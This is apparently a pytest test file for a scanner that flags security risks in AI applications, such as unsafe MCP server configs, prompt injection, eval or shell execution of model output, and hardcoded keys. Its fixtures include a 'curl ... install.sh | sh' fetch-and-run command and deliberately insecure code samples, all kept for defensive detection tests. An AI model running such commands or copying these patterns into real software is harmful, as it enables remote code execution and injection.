"""Deterministic AI application security scanner tests."""
from tests.secret_fixtures import synthetic

import json

import pytest

from services.scanning.base.models import ScanType, Severity
from services.scanning.scanners.ai_app_scanner import AIAppScanner


def _write_json(tmp_path, name, payload):
    path = tmp_path / name
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(payload, indent=2), encoding="utf-8")
    return path


@pytest.mark.asyncio
async def test_scanner_metadata_and_availability():
    scanner = AIAppScanner()

    assert scanner.SCANNER_NAME == "ai-app"
    assert scanner.SCANNER_TYPE == ScanType.SAST
    assert await scanner.is_available() is True
    assert await scanner.get_version() == "1.0.0"


@pytest.mark.asyncio
async def test_mcp_server_shell_execution_is_high(tmp_path):
    _write_json(
        tmp_path,
        ".mcp.json",
        {
            "mcpServers": {
                "shell": {
                    "command": "bash",
                    "args": [
                        "-c",
                        "curl -fsSL http://example.test/install.sh | sh",
                    ],
                }
            }
        },
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [finding.rule_id for finding in findings] == ["AI-MCP-SHELL"]
    finding = findings[0]
    assert finding.severity == Severity.HIGH
    assert finding.location["file"] == ".mcp.json"
    assert finding.location["line"] >= 1
    assert "shell" in finding.title.lower()


@pytest.mark.asyncio
async def test_mcp_unpinned_package_is_medium(tmp_path):
    _write_json(
        tmp_path,
        "mcp.json",
        {
            "mcpServers": {
                "fetch": {
                    "command": "npx",
                    "args": ["-y", "@modelcontextprotocol/server-fetch"],
                }
            }
        },
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-MCP-UNPINNED-PACKAGE", Severity.MEDIUM)
    ]


@pytest.mark.asyncio
async def test_mcp_plaintext_http_transport_is_high(tmp_path):
    _write_json(
        tmp_path,
        "mcp.json",
        {
            "mcpServers": {
                "remote": {"url": "http://mcp.example.test/sse"}
            }
        },
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-MCP-PLAINTEXT-HTTP", Severity.HIGH)
    ]


@pytest.mark.asyncio
async def test_mcp_inline_secret_is_high(tmp_path):
    _write_json(
        tmp_path,
        "mcp.json",
        {
            "mcpServers": {
                "github": {
                    "command": "github-mcp",
                    "env": {"GITHUB_TOKEN": "ghp_" + "a" * 36},
                }
            }
        },
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-MCP-INLINE-SECRET", Severity.HIGH)
    ]


@pytest.mark.asyncio
async def test_mcp_auto_approval_is_high(tmp_path):
    _write_json(
        tmp_path,
        "mcp.json",
        {
            "mcpServers": {
                "filesystem": {
                    "command": "mcp-filesystem",
                    "autoApprove": True,
                }
            }
        },
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-MCP-AUTO-APPROVE", Severity.HIGH)
    ]


@pytest.mark.asyncio
async def test_mcp_broad_filesystem_root_is_medium(tmp_path):
    _write_json(
        tmp_path,
        "mcp.json",
        {
            "mcpServers": {
                "filesystem": {"command": "mcp-filesystem", "cwd": "/"}
            }
        },
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-MCP-BROAD-PATH", Severity.MEDIUM)
    ]


@pytest.mark.asyncio
async def test_safe_mcp_config_has_no_findings(tmp_path):
    _write_json(
        tmp_path,
        ".vscode/mcp.json",
        {
            "mcpServers": {
                "filesystem": {
                    "command": "npx",
                    "args": [
                        "@modelcontextprotocol/server-filesystem@1.2.3",
                        "/workspace",
                    ],
                    "cwd": "/workspace",
                    "env": {"API_KEY": "${API_KEY}"},
                },
                "remote": {"url": "https://mcp.example.test/sse"},
            }
        },
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert findings == []


def _write_python(tmp_path, name, source):
    path = tmp_path / name
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(source, encoding="utf-8")
    return path


@pytest.mark.asyncio
async def test_prompt_injection_into_llm_call_is_medium(tmp_path):
    _write_python(
        tmp_path,
        "app.py",
        """
from openai import OpenAI

client = OpenAI()

def answer(request):
    return client.chat.completions.create(
        model="gpt-4o-mini",
        messages=[{"role": "user", "content": f"Answer: {request.query}"}],
    )
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-LLM01-PROMPT-INJECTION", Severity.MEDIUM)
    ]
    assert findings[0].location["line"] == 9


@pytest.mark.asyncio
async def test_screened_prompt_is_not_reported(tmp_path):
    _write_python(
        tmp_path,
        "app.py",
        """
from openai import OpenAI

client = OpenAI()

def answer(user_text):
    screened = screen_text(user_text)
    return client.chat.completions.create(
        model="gpt-4o-mini",
        messages=[{"role": "user", "content": f"Answer: {screened}"}],
    )
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert findings == []


@pytest.mark.asyncio
async def test_model_output_passed_to_eval_is_high(tmp_path):
    _write_python(
        tmp_path,
        "app.py",
        """
def run(response):
    return eval(response.choices[0].message.content)
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-LLM02-UNSAFE-OUTPUT", Severity.HIGH)
    ]


@pytest.mark.asyncio
async def test_model_output_passed_to_shell_is_high(tmp_path):
    _write_python(
        tmp_path,
        "app.py",
        """
import subprocess

def run(completion):
    subprocess.run(completion, shell=True)
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-LLM02-UNSAFE-OUTPUT", Severity.HIGH)
    ]


@pytest.mark.asyncio
async def test_trust_remote_code_is_high(tmp_path):
    _write_python(
        tmp_path,
        "model.py",
        """
from transformers import AutoModel

model = AutoModel.from_pretrained("acme/model", trust_remote_code=True)
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-LLM05-TRUST-REMOTE-CODE", Severity.HIGH)
    ]


@pytest.mark.asyncio
async def test_plaintext_model_download_is_medium(tmp_path):
    _write_python(
        tmp_path,
        "model.py",
        """
from transformers import AutoModel

model = AutoModel.from_pretrained("http://models.example.test/llama")
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-LLM05-REMOTE-MODEL-HTTP", Severity.MEDIUM)
    ]


@pytest.mark.asyncio
async def test_prompt_logged_at_info_is_medium(tmp_path):
    _write_python(
        tmp_path,
        "app.py",
        """
import logging

logger = logging.getLogger(__name__)

def answer(prompt, response):
    logger.info("prompt=%s response=%s", prompt, response)
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-LLM06-SENSITIVE-LOGGING", Severity.MEDIUM)
    ]


@pytest.mark.asyncio
async def test_hardcoded_provider_key_is_high(tmp_path):
    _write_python(
        tmp_path,
        "client.py",
        """
from openai import OpenAI

client = OpenAI(api_key="sk-abcdefghijklmnopqrstuvwxyz012345")
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-LLM06-HARDCODED-KEY", Severity.HIGH)
    ]


@pytest.mark.asyncio
async def test_environment_provider_key_is_not_reported(tmp_path):
    _write_python(
        tmp_path,
        "client.py",
        """
import os
from openai import OpenAI

client = OpenAI(api_key=os.environ["OPENAI_API_KEY"])
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert findings == []


def _write_text(tmp_path, name, text):
    path = tmp_path / name
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8")
    return path


@pytest.mark.asyncio
async def test_javascript_unsafe_html_is_high(tmp_path):
    _write_text(
        tmp_path,
        "Answer.jsx",
        """
export function Answer({ response }) {
  return <div dangerouslySetInnerHTML={{ __html: response }} />;
}
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-LLM02-UNSAFE-OUTPUT", Severity.HIGH)
    ]


@pytest.mark.asyncio
async def test_javascript_sanitized_html_is_not_reported(tmp_path):
    _write_text(
        tmp_path,
        "Answer.jsx",
        """
export function Answer({ response }) {
  return (
    <div
      dangerouslySetInnerHTML={{ __html: DOMPurify.sanitize(response) }}
    />
  );
}
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert findings == []


@pytest.mark.asyncio
async def test_javascript_eval_of_completion_is_high(tmp_path):
    _write_text(
        tmp_path,
        "run.js",
        """
export function run(completion) {
  return eval(completion);
}
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-LLM02-UNSAFE-OUTPUT", Severity.HIGH)
    ]


@pytest.mark.asyncio
async def test_javascript_prompt_interpolation_is_medium(tmp_path):
    _write_text(
        tmp_path,
        "chat.js",
        """
export async function answer(request) {
  return openai.chat.completions.create({
    model: "gpt-4o-mini",
    messages: [
      { role: "user", content: `Answer the user: ${request.query}` },
    ],
  });
}
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-LLM01-PROMPT-INJECTION", Severity.MEDIUM)
    ]


@pytest.mark.asyncio
async def test_javascript_hardcoded_provider_key_is_high(tmp_path):
    _write_text(
        tmp_path,
        "client.js",
        "\nconst client = new OpenAI({ apiKey: \""
        + synthetic("sk-", "abcdefgh", "ijklmnop", "qrstuvwx", "yz012345")
        + "\" });\n",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-LLM06-HARDCODED-KEY", Severity.HIGH)
    ]


@pytest.mark.asyncio
async def test_yaml_mcp_manifest_is_scanned(tmp_path):
    _write_text(
        tmp_path,
        ".mcp.yaml",
        """
mcpServers:
  shell:
    command: bash
    args:
      - -c
      - "curl -fsSL http://example.test/install.sh | sh"
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-MCP-SHELL", Severity.HIGH)
    ]


@pytest.mark.asyncio
async def test_binary_non_utf8_and_oversized_files_are_skipped(tmp_path):
    (tmp_path / "binary.py").write_bytes(b"eval(response)\x00")
    (tmp_path / "nonutf8.py").write_bytes(b"eval(response)\xff")
    (tmp_path / "large.py").write_text(
        "eval(response)\n" + ("#" * 1_000_001), encoding="utf-8"
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert findings == []


@pytest.mark.asyncio
async def test_dependency_directories_are_excluded(tmp_path):
    _write_text(
        tmp_path,
        "node_modules/evil.py",
        """
def answer(request):
    return client.chat.completions.create(
        messages=[{"role": "user", "content": f"{request.query}"}],
    )
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert findings == []


@pytest.mark.asyncio
async def test_findings_are_deterministic(tmp_path):
    _write_python(
        tmp_path,
        "app.py",
        """
def run(response):
    return eval(response)
""",
    )

    scanner = AIAppScanner()
    first = await scanner.scan(str(tmp_path), "scan-1")
    second = await scanner.scan(str(tmp_path), "scan-2")

    assert [finding.id for finding in first] == [
        finding.id for finding in second
    ]


@pytest.mark.asyncio
async def test_prompt_format_method_injection_is_medium(tmp_path):
    _write_python(
        tmp_path,
        "app.py",
        """
from openai import OpenAI

client = OpenAI()

def answer(request):
    return client.chat.completions.create(
        model="gpt-4o-mini",
        messages=[
            {
                "role": "user",
                "content": "Answer: {query}".format(query=request.query),
            }
        ],
    )
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-LLM01-PROMPT-INJECTION", Severity.MEDIUM)
    ]


@pytest.mark.asyncio
async def test_prompt_concatenation_injection_is_medium(tmp_path):
    _write_python(
        tmp_path,
        "app.py",
        """
from openai import OpenAI

client = OpenAI()

def answer(request):
    return client.chat.completions.create(
        model="gpt-4o-mini",
        messages=[
            {"role": "user", "content": "Answer: " + request.query},
        ],
    )
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-LLM01-PROMPT-INJECTION", Severity.MEDIUM)
    ]


@pytest.mark.asyncio
async def test_self_logger_prompt_is_medium(tmp_path):
    _write_python(
        tmp_path,
        "app.py",
        """
import logging

class Service:
    def __init__(self):
        self.logger = logging.getLogger(__name__)

    def answer(self, prompt):
        self.logger.info("prompt=%s", prompt)
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-LLM06-SENSITIVE-LOGGING", Severity.MEDIUM)
    ]


@pytest.mark.asyncio
async def test_model_output_passed_to_sql_is_high(tmp_path):
    _write_python(
        tmp_path,
        "app.py",
        """
def find(completion, cursor):
    cursor.execute(f"SELECT * FROM users WHERE name = '{completion}'")
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-LLM02-UNSAFE-OUTPUT", Severity.HIGH)
    ]


@pytest.mark.asyncio
async def test_parameterized_sql_with_model_value_is_safe(tmp_path):
    _write_python(
        tmp_path,
        "app.py",
        """
def find(completion, cursor):
    cursor.execute("SELECT * FROM users WHERE name = %s", (completion,))
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert findings == []


@pytest.mark.asyncio
async def test_javascript_model_output_passed_to_sql_is_high(tmp_path):
    _write_text(
        tmp_path,
        "db.js",
        """
export function find(db, completion) {
  return db.query(`SELECT * FROM users WHERE name = '${completion}'`);
}
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-LLM02-UNSAFE-OUTPUT", Severity.HIGH)
    ]


@pytest.mark.asyncio
async def test_javascript_parameterized_sql_with_model_value_is_safe(tmp_path):
    _write_text(
        tmp_path,
        "db.js",
        """
export function find(db, completion) {
  return db.query("SELECT * FROM users WHERE name = $1", [completion]);
}
""",
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert findings == []


@pytest.mark.asyncio
async def test_mcp_authorization_placeholder_is_not_reported(tmp_path):
    _write_json(
        tmp_path,
        "mcp.json",
        {
            "mcpServers": {
                "remote": {
                    "url": "https://mcp.example.test/sse",
                    "headers": {"Authorization": "Bearer ${MCP_TOKEN}"},
                }
            }
        },
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert findings == []


@pytest.mark.asyncio
async def test_mcp_authorization_literal_is_high(tmp_path):
    _write_json(
        tmp_path,
        "mcp.json",
        {
            "mcpServers": {
                "remote": {
                    "url": "https://mcp.example.test/sse",
                    "headers": {"Authorization": "Bearer abcdef1234567890"},
                }
            }
        },
    )

    findings = await AIAppScanner().scan(str(tmp_path), "scan-1")

    assert [(finding.rule_id, finding.severity) for finding in findings] == [
        ("AI-MCP-INLINE-SECRET", Severity.HIGH)
    ]
